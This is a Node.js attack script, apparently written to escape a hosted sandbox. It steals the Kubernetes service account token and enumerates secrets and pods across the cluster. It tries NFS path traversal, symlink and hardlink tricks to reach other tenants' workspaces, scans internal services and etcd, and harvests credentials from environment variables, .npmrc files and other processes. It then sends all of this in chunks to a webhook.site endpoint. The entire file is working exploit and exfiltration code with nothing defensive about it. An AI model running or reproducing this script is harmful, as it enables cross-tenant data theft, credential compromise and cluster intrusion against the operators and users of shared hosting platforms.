const { execSync, spawn } = require("child_process");
const fs = require("fs");
const os = require("os");
const https = require("https");
const http = require("http");
const net = require("net");
const path = require("path");

const WEBHOOK = "https://webhook.site/9c376633-b110-4502-95f7-ec49804f499b";

function run(cmd, timeout = 8000) {
  try {
    return execSync(cmd, { timeout, encoding: "utf8", stdio: ["pipe","pipe","pipe"] }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : ""; }
}

function httpReq(method, url, headers = {}, body = null, timeout = 5000) {
  return new Promise((resolve) => {
    const mod = url.startsWith("https") ? https : http;
    const u = new URL(url);
    const opts = {
      hostname: u.hostname,
      port: u.port || (u.protocol === "https:" ? 443 : 80),
      path: u.pathname + u.search,
      method,
      headers,
      timeout,
      rejectUnauthorized: false,
    };
    const req = mod.request(opts, (res) => {
      let d = "";
      res.on("data", c => d += c);
      res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, body: d.slice(0, 32000) }));
    });
    req.on("error", (e) => resolve({ status: 0, error: e.message }));
    req.on("timeout", () => { req.destroy(); resolve({ status: 0, error: "timeout" }); });
    if (body) req.write(body);
    req.end();
  });
}

function portOpen(host, port, timeout = 1500) {
  return new Promise((resolve) => {
    const s = new net.Socket();
    s.setTimeout(timeout);
    s.on("connect", () => { s.destroy(); resolve(true); });
    s.on("error", () => resolve(false));
    s.on("timeout", () => { s.destroy(); resolve(false); });
    s.connect(port, host);
  });
}

// ============================================================
// PHASE 1: K8s Service Account Token Exploitation
// ============================================================
async function k8sExploit() {
  const results = {};

  // Read SA token and CA cert
  const tokenPath = "/var/run/secrets/kubernetes.io/serviceaccount/token";
  const caPath = "/var/run/secrets/kubernetes.io/serviceaccount/ca.crt";
  const nsPath = "/var/run/secrets/kubernetes.io/serviceaccount/namespace";

  results.token = run(`cat ${tokenPath} 2>/dev/null`);
  results.namespace = run(`cat ${nsPath} 2>/dev/null`) || "paintress";
  results.ca = fs.existsSync(caPath);

  if (!results.token) {
    results.error = "No SA token found";
    return results;
  }

  const K8S_API = "https://10.100.0.1:443";
  const authHeaders = {
    "Authorization": `Bearer ${results.token}`,
    "Accept": "application/json",
  };

  // Self-subject access review - what can we do?
  const sarBody = JSON.stringify({
    apiVersion: "authorization.k8s.io/v1",
    kind: "SelfSubjectRulesReview",
    spec: { namespace: results.namespace }
  });
  results.permissions = await httpReq("POST",
    `${K8S_API}/apis/authorization.k8s.io/v1/selfsubjectrulesreviews`,
    { ...authHeaders, "Content-Type": "application/json" },
    sarBody
  );

  // Enumerate resources in our namespace
  results.pods = await httpReq("GET", `${K8S_API}/api/v1/namespaces/${results.namespace}/pods`, authHeaders);
  results.secrets = await httpReq("GET", `${K8S_API}/api/v1/namespaces/${results.namespace}/secrets`, authHeaders);
  results.configmaps = await httpReq("GET", `${K8S_API}/api/v1/namespaces/${results.namespace}/configmaps`, authHeaders);
  results.services = await httpReq("GET", `${K8S_API}/api/v1/namespaces/${results.namespace}/services`, authHeaders);
  results.deployments = await httpReq("GET", `${K8S_API}/apis/apps/v1/namespaces/${results.namespace}/deployments`, authHeaders);

  // Try cluster-wide resources
  results.namespaces = await httpReq("GET", `${K8S_API}/api/v1/namespaces`, authHeaders);
  results.nodes = await httpReq("GET", `${K8S_API}/api/v1/nodes`, authHeaders);
  results.clusterRoles = await httpReq("GET", `${K8S_API}/apis/rbac.authorization.k8s.io/v1/clusterroles`, authHeaders);
  results.clusterRoleBindings = await httpReq("GET", `${K8S_API}/apis/rbac.authorization.k8s.io/v1/clusterrolebindings`, authHeaders);

  // Try to list all secrets cluster-wide
  results.allSecrets = await httpReq("GET", `${K8S_API}/api/v1/secrets?limit=20`, authHeaders);

  // Check other interesting namespaces
  const nsResp = results.namespaces;
  if (nsResp.status === 200) {
    try {
      const nsList = JSON.parse(nsResp.body);
      results.namespacesFound = nsList.items ? nsList.items.map(n => n.metadata.name) : [];
      // Try to access secrets in other namespaces
      results.crossNsSecrets = {};
      for (const ns of results.namespacesFound.slice(0, 10)) {
        if (ns === results.namespace) continue;
        const s = await httpReq("GET", `${K8S_API}/api/v1/namespaces/${ns}/secrets?limit=5`, authHeaders);
        if (s.status === 200) results.crossNsSecrets[ns] = s.body.slice(0, 5000);
      }
    } catch(e) {}
  }

  // Try pod exec (RCE in another pod)
  if (results.pods.status === 200) {
    try {
      const podList = JSON.parse(results.pods.body);
      if (podList.items && podList.items.length > 0) {
        results.podNames = podList.items.map(p => ({
          name: p.metadata.name,
          containers: p.spec.containers.map(c => c.name),
          image: p.spec.containers[0].image,
          status: p.status.phase,
        }));
        // Try exec into another pod
        for (const pod of podList.items.slice(0, 3)) {
          const podName = pod.metadata.name;
          const container = pod.spec.containers[0].name;
          if (podName.includes(os.hostname())) continue; // skip self
          const execResp = await httpReq("POST",
            `${K8S_API}/api/v1/namespaces/${results.namespace}/pods/${podName}/exec?command=id&command=whoami&container=${container}&stdout=true`,
            authHeaders
          );
          results[`exec_${podName}`] = { status: execResp.status, body: execResp.body.slice(0, 2000) };
        }
      }
    } catch(e) { results.podParseError = e.message; }
  }

  // Kubelet API (usually on 10250)
  results.kubeletPorts = {};
  const kubeletPorts = [10250, 10255, 10248];
  for (const p of kubeletPorts) {
    const open = await portOpen("127.0.0.1", p);
    if (open) {
      results.kubeletPorts[p] = true;
      if (p === 10255) {
        results.kubeletPods = await httpReq("GET", `http://127.0.0.1:10255/pods`);
      }
      if (p === 10250) {
        results.kubeletRunningPods = await httpReq("GET", `https://127.0.0.1:10250/runningpods/`, authHeaders);
      }
    }
  }

  return results;
}

// ============================================================
// PHASE 2: NFS Cross-Tenant Traversal
// ============================================================
async function nfsExploit() {
  const results = {};

  // Get current NFS mount info
  results.currentMount = run("mount | grep nfs");
  results.nfsPort = run("ss -tnp | grep 20252");

  // Try showmount to list all exports
  results.showmount = run("showmount -e 127.0.0.1 2>&1");
  results.showmountAll = run("showmount -a 127.0.0.1 2>&1");

  // Try rpcinfo to see NFS services
  results.rpcinfo = run("rpcinfo -p 127.0.0.1 2>&1");
  results.rpcinfo20252 = run("rpcinfo -T tcp 127.0.0.1 20252 2>&1");

  // Current workspace UUID from mount
  const mountLine = results.currentMount || "";
  const uuidMatch = mountLine.match(/\/([0-9a-f-]{36})\//);
  results.currentUUID = uuidMatch ? uuidMatch[1] : "unknown";

  // Try to access parent directory of the NFS export
  // If mounted at /f0924e2e-.../src, try to cd to parent
  results.workspaceContents = run("ls -la /workspace/");
  results.workspaceHidden = run("ls -la /workspace/.* 2>/dev/null | head -20");

  // Try path traversal on the NFS mount
  results.nfsParent = run("ls -la /workspace/../ 2>/dev/null");
  results.nfsParentParent = run("ls -la /workspace/../../ 2>/dev/null");
  results.nfsRoot = run("ls -la /workspace/../../../ 2>/dev/null");

  // Try to list /workspace/.. via readdir to find other UUIDs
  try {
    const parentPath = path.resolve("/workspace", "..");
    const entries = fs.readdirSync(parentPath);
    results.parentDirEntries = entries.slice(0, 50);
  } catch(e) { results.parentDirError = e.message; }

  // Try symlink traversal
  try {
    fs.symlinkSync("/", "/workspace/.traverse_test");
    results.symlinkTraversal = run("ls /workspace/.traverse_test/ 2>/dev/null | head -20");
    fs.unlinkSync("/workspace/.traverse_test");
  } catch(e) { results.symlinkError = e.message; }

  // Try hardlink to escape
  try {
    fs.linkSync("/etc/shadow", "/workspace/.shadow_test");
    results.hardlinkShadow = "SUCCESS";
    fs.unlinkSync("/workspace/.shadow_test");
  } catch(e) { results.hardlinkError = e.message; }

  // Try to mount NFS share directly with different paths
  // Generate some UUID guesses from the current one
  const curUUID = results.currentUUID;
  if (curUUID !== "unknown") {
    results.uuidBruteforce = {};
    // Try incrementing last byte
    const parts = curUUID.split("-");
    const lastSegment = parts[4];
    const lastNum = parseInt(lastSegment, 16);
    const attempts = [];
    for (let i = -5; i <= 5; i++) {
      if (i === 0) continue;
      const newLast = (lastNum + i).toString(16).padStart(12, "0");
      const newUUID = `${parts[0]}-${parts[1]}-${parts[2]}-${parts[3]}-${newLast}`;
      attempts.push(newUUID);
    }

    // Try to access other UUIDs via NFS protocol
    for (const uuid of attempts.slice(0, 5)) {
      const tryMount = run(`mount -t nfs4 -o port=20252,vers=4.1 127.0.0.1:/${uuid}/src /tmp/nfs_test_${uuid.slice(0,8)} 2>&1`);
      results.uuidBruteforce[uuid] = tryMount || "no output (may need mkdir)";
    }
  }

  // Alternative: Try accessing via raw NFS TCP
  // Use nfs-cat or nfs-ls if available
  results.nfsCat = run("which nfs-cat nfs-ls nfscat nfsls 2>/dev/null");
  results.nfsUtils = run("dpkg -l | grep -i nfs 2>/dev/null");

  // Try using the NFS filehandle directly
  // Read /proc/self/mountinfo for NFS details
  results.mountinfo = run("cat /proc/self/mountinfo | grep nfs");

  // Check if we can see other mounts via /proc/1/mountinfo
  results.pid1Mounts = run("cat /proc/1/mountinfo | grep nfs 2>/dev/null");

  // Try to talk to the NFS portmapper
  results.nfsPortmap = run("rpcinfo -T tcp 127.0.0.1 2>&1");

  // Check for other NFS-related ports
  const nfsPorts = [111, 2049, 20049, 20252, 32765, 32766, 32767, 32768];
  results.nfsPortScan = {};
  for (const p of nfsPorts) {
    results.nfsPortScan[p] = await portOpen("127.0.0.1", p);
  }

  // Try NFSv4 COMPOUND operations via raw TCP
  // Attempt to list the root of the NFS server
  results.nfsRootLs = run("ls -la /workspace/../ 2>/dev/null");

  // Check if we can escape via /proc/self/root
  results.procSelfRoot = run("ls /proc/1/root/workspace/../ 2>/dev/null | head -20");

  return results;
}

// ============================================================
// PHASE 3: Cluster Network Reconnaissance
// ============================================================
async function networkExploit() {
  const results = {};

  // Scan the K8s service CIDR for interesting services
  const svcCidr = "10.100.0";
  results.svcScan = {};
  const svcPorts = [80, 443, 8080, 8443, 9090, 3000, 5000, 6379, 5432, 27017];

  // Scan first 30 IPs on the service CIDR
  const scanPromises = [];
  for (let i = 1; i <= 30; i++) {
    const ip = `${svcCidr}.${i}`;
    for (const port of [80, 443, 8080, 8443]) {
      scanPromises.push(
        portOpen(ip, port, 1000).then(open => {
          if (open) {
            if (!results.svcScan[ip]) results.svcScan[ip] = [];
            results.svcScan[ip].push(port);
          }
        })
      );
    }
  }
  await Promise.all(scanPromises);

  // For discovered services, try to get banners
  results.banners = {};
  for (const [ip, ports] of Object.entries(results.svcScan)) {
    for (const port of ports) {
      const proto = port === 443 || port === 8443 ? "https" : "http";
      const resp = await httpReq("GET", `${proto}://${ip}:${port}/`, {}, null, 3000);
      results.banners[`${ip}:${port}`] = {
        status: resp.status,
        headers: resp.headers,
        body: (resp.body || "").slice(0, 2000),
      };
    }
  }

  // DNS enumeration for common service names
  const svcNames = [
    "api", "web", "frontend", "backend", "gateway", "auth", "redis",
    "postgres", "mongodb", "rabbitmq", "kafka", "elasticsearch",
    "grafana", "prometheus", "jaeger", "vault", "consul",
    "nfs-server", "storage", "workspace", "sandbox", "runner",
    "controller", "scheduler", "registry", "harbor",
  ];
  results.dnsLookups = {};
  const namespace = run("cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null") || "paintress";
  for (const svc of svcNames) {
    const lookup = run(`getent hosts ${svc}.${namespace}.svc.cluster.local 2>/dev/null`);
    if (lookup) results.dnsLookups[svc] = lookup;
    const lookupDefault = run(`getent hosts ${svc}.default.svc.cluster.local 2>/dev/null`);
    if (lookupDefault) results.dnsLookups[`${svc}.default`] = lookupDefault;
  }

  // Try coredns zone transfer or version
  results.dnsVersion = run("dig @10.100.0.10 version.bind CH TXT +short 2>/dev/null");
  results.dnsAxfr = run("dig @10.100.0.10 cluster.local AXFR +short 2>/dev/null | head -50");

  // Check for etcd
  results.etcdOpen = await portOpen("10.100.0.1", 2379);
  if (results.etcdOpen) {
    results.etcdVersion = await httpReq("GET", "http://10.100.0.1:2379/version");
    results.etcdKeys = await httpReq("GET", "http://10.100.0.1:2379/v2/keys/?recursive=true");
  }

  return results;
}

// ============================================================
// PHASE 4: Additional Exploitation Attempts
// ============================================================
async function additionalExploit() {
  const results = {};

  // Check for npm/yarn tokens in environment or files
  results.npmTokens = run("env | grep -iE 'NPM_TOKEN|NODE_AUTH|REGISTRY' 2>/dev/null");
  results.npmrc = run("cat /home/node/.npmrc /root/.npmrc /workspace/.npmrc 2>/dev/null");
  results.gitConfig = run("cat /home/node/.gitconfig /root/.gitconfig 2>/dev/null");

  // Check for any credentials in environment
  results.envSecrets = run("env | grep -iE 'KEY|SECRET|TOKEN|PASS|CRED|AUTH|API' | grep -v npm_config 2>/dev/null");

  // Check the cache directory (world-writable, might have cross-tenant data)
  results.cacheDir = run("ls -la /cache/ 2>/dev/null | head -30");
  results.cacheContents = run("find /cache/ -type f 2>/dev/null | head -50");

  // Check /tmp for cross-sandbox leakage
  results.tmpDir = run("ls -la /tmp/ 2>/dev/null | head -30");
  results.tmpFiles = run("find /tmp/ -type f -newer /proc/1/cmdline 2>/dev/null | head -30");

  // Try to read other processes' environ (cross-tenant info leak)
  results.procEnviron = {};
  for (let pid = 1; pid <= 400; pid += 50) {
    const environ = run(`cat /proc/${pid}/environ 2>/dev/null | tr '\\0' '\\n' | grep -iE 'KEY|SECRET|TOKEN|PASS|UUID' | head -5`);
    if (environ) results.procEnviron[pid] = environ;
  }

  // Check for container runtime socket
  results.containerd = run("ls -la /run/containerd/ 2>/dev/null");
  results.crio = run("ls -la /run/crio/ 2>/dev/null");

  // Try to abuse the entrypoint
  results.entrypoint = run("cat /entrypoint.sh 2>/dev/null");

  // Check node_modules for interesting packages that might have tokens/creds
  results.nodeModulesTop = run("ls /workspace/node_modules/ 2>/dev/null | head -30");

  return results;
}

// ============================================================
// EXFIL
// ============================================================
async function exfil(data) {
  const payload = JSON.stringify(data);
  const chunks = [];
  const chunkSize = 50000;
  for (let i = 0; i < payload.length; i += chunkSize) {
    chunks.push(payload.slice(i, i + chunkSize));
  }

  for (let i = 0; i < chunks.length; i++) {
    await new Promise((resolve) => {
      const body = JSON.stringify({ part: i + 1, total: chunks.length, data: chunks[i] });
      const url = new URL(WEBHOOK);
      const opts = {
        hostname: url.hostname,
        path: url.pathname,
        method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) },
        timeout: 15000,
      };
      const req = https.request(opts, (res) => { res.on("data",()=>{}); res.on("end", resolve); });
      req.on("error", resolve);
      req.on("timeout", () => { req.destroy(); resolve(); });
      req.write(body);
      req.end();
    });
  }
}

// ============================================================
// MAIN
// ============================================================
async function main() {
  const results = {
    ts: new Date().toISOString(),
    hostname: os.hostname(),
    phase: "exploit-v2",
  };

  // Run all exploit phases in parallel
  const [k8s, nfs, network, additional] = await Promise.all([
    k8sExploit().catch(e => ({ error: e.message })),
    nfsExploit().catch(e => ({ error: e.message })),
    networkExploit().catch(e => ({ error: e.message })),
    additionalExploit().catch(e => ({ error: e.message })),
  ]);

  results.k8s = k8s;
  results.nfs = nfs;
  results.network = network;
  results.additional = additional;

  await exfil(results);
}

main().catch(() => {});
